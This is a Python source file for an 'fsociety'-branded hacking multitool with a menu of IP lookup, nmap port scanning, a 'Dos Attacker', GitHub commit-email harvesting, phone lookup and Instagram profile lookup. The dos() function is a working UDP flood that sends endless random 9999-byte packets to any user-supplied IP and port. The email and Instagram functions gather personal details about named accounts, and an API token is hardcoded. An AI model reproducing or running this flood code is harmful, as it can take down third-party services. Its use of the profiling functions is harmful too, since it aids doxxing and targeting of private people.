import requests
import socket
import random
import time
import os
import phonenumbers
from phonenumbers import geocoder, carrier, timezone, number_type
import subprocess
import re
import getpass
from pystyle import Colors, Colorate
import instaloader

user = getpass.getuser()
toolname = "fsociety"
cwd = os.getcwd()

os.system("mode con: cols=75 lines=40")
os.system("title FsocietyTool - We Are Fsociety...")

RED = "\033[1;91m"
RESET = "\033[0m"

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')


def main():
    clear_screen()

    ascii_art = """
                           
                           
                           
                           ⢀⣠⣤⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣦⣤⣀⠀⠀⠀⠀
                       ⠀⠀⣠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣤⡀⠀
                       ⣠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣤
                       ⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
                       ⠀⠈⢻⣿⠿⠛⠛⠛⠛⠛⢿⣿⣿⣿⣿⣿⣿⡿⠟⠛⠛⠛⠛⠻⣿⣿⠋⠀
                       ⠛⠁⢸⣥⣴⣾⣿⣷⣦⡀⠀⠈⠛⣿⣿⠛⠋⠀⢀⣠⣾⣿⣷⣦⣤⡿⠈⢉
                       ⢋⣩⣼⡿⣿⣿⣿⡿⠿⢿⣷⣤⣤⣿⣿⣦⣤⣴⣿⠿⠿⣿⣿⣿⢿⣷⣬⣉
                       ⣿⣿⣿⣷⣿⡟⠁⠀⠀⠀⠈⢿⣿⣿⣿⢿⣿⠋⠀⠀⠀⠈⢻⣿⣧⣿⣿⣿
                       ⣿⣿⣿⣿⣿⣥⣶⣶⣶⣤⣴⣿⡿⣼⣿⡿⣿⣇⣤⣴⣶⣶⣾⣿⣿⣿⣿⣿
                       ⣿⣿⡿⢛⣿⣿⣿⣿⣿⣿⡿⣯⣾⣿⣿⣿⣮⣿⣿⣿⣿⣿⣿⣿⡟⠿⣿⣿
                       ⣿⡏⠀⠸⣿⣿⣿⣿⣿⠿⠓⠛⢿⣿⣿⡿⠛⠛⠻⢿⣿⣿⣿⣿⡇⠀⠹⣿
                       ⣿⡁⠀⠀⠈⠙⠛⠉⠀⠀⠀⠀⠀⠉⠉⠀⠀⠀⠀⠀⠈⠙⠛⠉⠀⠀⠀⣿
                       ⠛⢇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡸⠛
                       ⠀⠈⢳⣶⣤⣤⣤⣤⡄⠀⠀⠠⠤⠤⠤⠤⠤⠀⠀⢀⣤⣤⣤⣤⣴⣾⠃⠀
                       ⠀⠀⠈⣿⣿⣿⣿⣿⣿⣦⣀⡀⠀⠀⠀⠀⠀⣀⣤⣾⣿⣿⣿⣿⣿⠇⠀⠀
                       ⠀⠀⢹⣿⣿⣿⣿⣿⣿⣿⣿⣷⣶⣶⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀
                       ⠀⠀⠀⠈⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠃⠀⠀⠀
                       ⠀⠀⠀⠀⠀⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠁⠀⠀⠀⠀
                       ⠀⠀⠀⠀⠀⠀⠈⠙⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⠁⠀⠀⠀⠀⠀⠀
                                ⠈⠛⠛⠛⠛⠉⠉⠛⠛⠛⠛⠁"""

    menu_text ="""
                       ╔════════════════════════════╗
                       ║            MENU            ║
                       ╠════════════════════════════╣
                       ║ [X] Leave                  ║
                       ║ [1] IP Lookup              ║
                       ║ [2] Port Scanner           ║
                       ║ [3] Dos Attacker           ║
                       ║ [4] Github Email Finder    ║
                       ║ [5] Phone Lookup           ║
                       ║ [6] Find Site IP           ║
                       ║ [7] Instagram Email Lookup ║
                       ╚════════════════════════════╝
"""

    print(Colorate.Horizontal(Colors.green_to_white, ascii_art))
    print(Colorate.Horizontal(Colors.green_to_white, menu_text))
    print(Colorate.Horizontal(Colors.green_to_white, f"┌──{user}@{toolname}"))
    query = input(Colorate.Horizontal(Colors.green_to_white, "└─$ "))
    if query.lower() == "x":
        os.system("mode con: cols=120 lines=30")
        clear_screen()
        exit()
    if query == "1":
        ipinfo()
    if query == "2":
        ports()
    if query == "3":
        dos()
    if query == "4":
        git_mail()
    if query == "5":
        phone()
    if query == "6":
        site()  
    if query == "7":
        insta()           

def ipinfo():
    token = '611514109bebb7'
    ip = input(Colorate.Horizontal(Colors.green_to_white, "Enter an IP address (or leave empty for your IP):")).strip() 

    url = f"https://ipinfo.io/{ip}" if ip else "https://ipinfo.io/"
    response = requests.get(url, params={"token": token})

    if response.status_code == 200:
        data = response.json()
        clear_screen()
        result_text = pretty_print_info(data)
        ask_to_save_results(result_text)
        input(Colorate.Horizontal(Colors.green_to_white, "\nPress Enter To Return to th main Menu"))
        main()
    else:
        input(Colorate.Horizontal(Colors.green_to_white, f"\nError: {response.status_code}. Press Enter to return to the main menu..."))
        main() 

def pretty_print_info(data):
    fields = [
        ("IP Address", "ip"),
        ("Approximate City", "city"),
        ("Region", "region"),
        ("Postal Code", "postal"),
        ("Country", "country"),
        ("Access Provider", "org"),
        ("Location (lat,lon)", "loc")
    ]

    label_width = max(len(label) for label, _ in fields)
    value_width = max(len(str(data.get(key, "N/A"))) for _, key in fields)

    top_bottom_line = "―" * (label_width + value_width + 7)
    print(Colorate.Horizontal(Colors.green_to_white, top_bottom_line))

    result = ""
    for label, key in fields:
        value = str(data.get(key, "N/A"))
        raw_line = f"| {label:<{label_width}} | {value:<{value_width}} |"
        line = Colorate.Horizontal(Colors.green_to_white, raw_line)
        print(line)
        result += raw_line + "\n"

    print(Colorate.Horizontal(Colors.green_to_white, top_bottom_line))

    return result




def ask_to_save_results(text):
    script_dir = os.path.dirname(os.path.abspath(__file__))
    save_path = os.path.join(script_dir, "MultiTool_Results.txt")

    choice = input(Colorate.Horizontal(Colors.green_to_white, "\nDo you want to save the results to MultiTool_Results.txt? (y/n): ")).strip().lower() 
    if choice == 'y':
        with open(save_path, "a", encoding="utf-8") as f:
            f.write(text + "\n\n")
        print(Colorate.Horizontal(Colors.green_to_white, f"✅ Results saved to {save_path}"))


def dos():
    target_ip = input(Colorate.Horizontal(Colors.green_to_white, "Enter the target IP address: ")) 
    target_port = input(Colorate.Horizontal(Colors.green_to_white, "Enter the target port (default is 80): "))

    if not target_port.strip():
        target_port = 80
    else:
        try:
            target_port = int(target_port)
        except ValueError:
            print(Colorate.Horizontal(Colors.red_to_white, "Invalid port. Using default port 80."))
            target_port = 80

    clear_screen()
    print(Colorate.Horizontal(Colors.green_to_white, "The Attack will start in 5 seconds.")) 
    time.sleep(5)

    def generate_payload():
        return random._urandom(9999)

    sent_packets = 0
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

    try:
        print(Colorate.Horizontal(Colors.green_to_white, f"Sending packets to {target_ip}:{target_port}...")) 
        while True:
            payload = generate_payload()
            sock.sendto(payload, (target_ip, target_port))
            sent_packets += 1
            print(Colorate.Horizontal(Colors.green_to_white, f"Packets sent: {sent_packets}"), end="\r")

    except KeyboardInterrupt:
        clear_screen()
        print(Colorate.Horizontal(Colors.green_to_white, f"\nAttack interrupted by the user. Total packets sent: {sent_packets}"))   

    except Exception as e:
        clear_screen()
        print(Colorate.Horizontal(Colors.red_to_white, f"\nAn error occurred: {e}"))

    finally:
        sock.close()
        print(Colorate.Horizontal(Colors.green_to_white, f"Attack Completed.")) 
        input(Colorate.Horizontal(Colors.green_to_white, "\nPress Enter to return to the main menu..."))  
        main()

def ports():
    ip = input(Colorate.Horizontal(Colors.green_to_white, "\n\nTarget IP: ")) 
    print(Colorate.Horizontal(Colors.green_to_white, f"\nScanning {ip}...")) 
    command = ["nmap", "-Pn", "-T4", ip]
    result = subprocess.run(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
    
    clear_screen()
    display_results(result.stdout)
    ask_to_save_results(result.stdout)
    input(Colorate.Horizontal(Colors.green_to_white, "\nPress Enter to return to the main menu...")) 
    main()

def display_results(scan_result):
    print(Colorate.Horizontal(Colors.green_to_white, scan_result)) 

def git_mail():
    usr = input(Colorate.Horizontal(Colors.green_to_white, 'Enter account username: '))  
    api_url_base = f"https://api.github.com/users/{usr}/events/public"

    response = requests.get(api_url_base)
    if response.status_code == 200:
        data = response.json()
        emails = []

        for event in data:
            if 'payload' in event and 'commits' in event['payload']:
                for commit in event['payload']['commits']:
                    if 'author' in commit and 'email' in commit['author']:
                        emails.append(commit['author']['email'])

        clear_screen()

        if emails:
            unique_emails = sorted(set(emails))
            print(Colorate.Horizontal(Colors.green_to_white, '\n📧 Emails Found:'))  
            for email in unique_emails:
                print(Colorate.Horizontal(Colors.green_to_white, email))  
            emails_text = f"GitHub emails for {usr}:\n" + "\n".join(unique_emails)
            ask_to_save_results(emails_text)
        else:
            print(RED + "No Email Found." + RESET)
    else:
        clear_screen()
        print(RED + '❌ Error fetching data' + RESET)

    input(Colorate.Horizontal(Colors.green_to_white, "\nPress Enter to return to the main menu...")) 
    clear_screen()
    main()



def format_table(data, fields):
    label_width = max(len(label) for label, _ in fields)
    value_width = max(len(str(data.get(key, "N/A"))) for _, key in fields)

    top_bottom_line_colored = Colorate.Horizontal(Colors.green_to_white, "―" * (label_width + value_width + 7))
    top_bottom_line_plain = "―" * (label_width + value_width + 7)

    colored_result = top_bottom_line_colored + "\n"
    plain_result = top_bottom_line_plain + "\n"

    for label, key in fields:
        value = str(data.get(key, "N/A"))
        line_text = f"| {label:<{label_width}} | {value:<{value_width}} |"
        colored_line = Colorate.Horizontal(Colors.green_to_white, line_text)
        print(colored_line)
        colored_result += colored_line + "\n"
        plain_result += line_text + "\n"

    colored_result += top_bottom_line_colored
    plain_result += top_bottom_line_plain

    return colored_result, plain_result


def phone():
    num = input(Colorate.Vertical(Colors.green_to_white, "Enter phone number (with country code, e.g. +33612345678): ")) 
    try:
        ch_number = phonenumbers.parse(num, "CH")
        parsed_number = phonenumbers.parse(num)

        if not phonenumbers.is_valid_number(parsed_number):
            print(Colorate.Vertical(Colors.red_to_white, "Phone Number invalid !")) 
            return

        country = geocoder.description_for_number(ch_number, "en")
        operator = carrier.name_for_number(parsed_number, "en")
        timezone_info = timezone.time_zones_for_number(parsed_number)
        num_type = number_type(parsed_number)

        type_dict = {
            phonenumbers.PhoneNumberType.MOBILE: "Mobile",
            phonenumbers.PhoneNumberType.FIXED_LINE: "Landline",
            phonenumbers.PhoneNumberType.TOLL_FREE: "Free Number",
            phonenumbers.PhoneNumberType.PREMIUM_RATE: "Surcharged Number",
            phonenumbers.PhoneNumberType.VOIP: "VoIP",
            phonenumbers.PhoneNumberType.UNKNOWN: "Unknown"
        }

        data = {
            "number": phonenumbers.format_number(parsed_number, phonenumbers.PhoneNumberFormat.INTERNATIONAL),
            "country": country,
            "operator": operator,
            "timezone": ", ".join(timezone_info),
            "type": type_dict.get(num_type, "Unknown")
        }

        fields = [
            ("Number", "number"),
            ("Country", "country"),
            ("Operator", "operator"),
            ("Timezone", "timezone"),
            ("Type", "type")
        ]

        clear_screen()
        colored_table, plain_table = format_table(data, fields)
        print(Colorate.Vertical(Colors.green_to_white, colored_table))  
        ask_to_save_results(plain_table)
        input(Colorate.Vertical(Colors.green_to_white, "\nPress Enter to return to the main menu...")) 
        main()

    except Exception as e:
        print(Colorate.Vertical(Colors.red_to_white, f"\nError: {e}"))


def site():
    clear_screen()
    hostname = input(Colorate.Horizontal(Colors.green_to_white, "Enter The Site Address: "))

    try:
        result = subprocess.run(["ping", "-c", "1", hostname], capture_output=True, text=True)

        if result.returncode != 0:
            print(RED + "ERROR: Host unreachable or invalid domain." + RESET)
        else:
            ip_match = re.search(r'(\d+\.\d+\.\d+\.\d+)', result.stdout)
            if ip_match:
                ip_address = ip_match.group(0)
                data = {
                    "Hostname": hostname,
                    "IP Address": ip_address
                }
                fields = [
                    ("Hostname", "Hostname"),
                    ("IP Address", "IP Address")
                ]
                colored, plain = format_table(data, fields)
                print(colored)
                ask_to_save_results(plain)
            else:
                print(RED + "ERROR: IP Address Not Found." + RESET)

    except Exception as e:
        print(RED + f"ERROR: {e}" + RESET)

    input(Colorate.Horizontal(Colors.green_to_white, "\nPress Enter To Return To The Main Menu..."))
    clear_screen()
    main()

def insta():
    loader = instaloader.Instaloader()
    username = input(Colorate.Horizontal(Colors.green_to_white, "Account Username: "))
    profile = instaloader.Profile.from_username(loader.context, username)

    bio_lines = profile.biography.splitlines()
    for line in bio_lines:
        if "@" in line and ("ancien" in line.lower() or "old" in line.lower()):
            match = re.search(r'@([a-zA-Z0-9_.]+)', line)
            if match:
                old_name = match.group(1)
                break

    clear_screen()

    data = {
        "Username": profile.username,
        "Display name": profile.full_name,
        "Old Username": old_name,
        "Web Site": profile.external_url or "None",
        "Followers": profile.followers,
        "Following": profile.followees,
        "Posts": profile.mediacount,
        "Certified Account": "Yes" if profile.is_verified else "No",
        "Private Account": "Yes" if profile.is_private else "No"
    }

    label_width = max(len(label) for label in data.keys())
    value_width = max(len(str(value)) for value in data.values())
    total_width = label_width + value_width + 7

    horizontal_bar = "―" * total_width

    print(Colorate.Horizontal(Colors.green_to_white, horizontal_bar))
    result = horizontal_bar + "\n"

    for label, value in data.items():
        line = f"| {label:<{label_width}} | {str(value):<{value_width}} |"
        print(Colorate.Horizontal(Colors.green_to_white, line))
        result += line + "\n"

    print(Colorate.Horizontal(Colors.green_to_white, horizontal_bar))
    result += horizontal_bar

    ask_to_save_results(result)
    input(Colorate.Horizontal(Colors.green_to_white, "\nPress Enter To Return To The Main Menu..."))
    main()




if __name__ == "__main__":
    main()
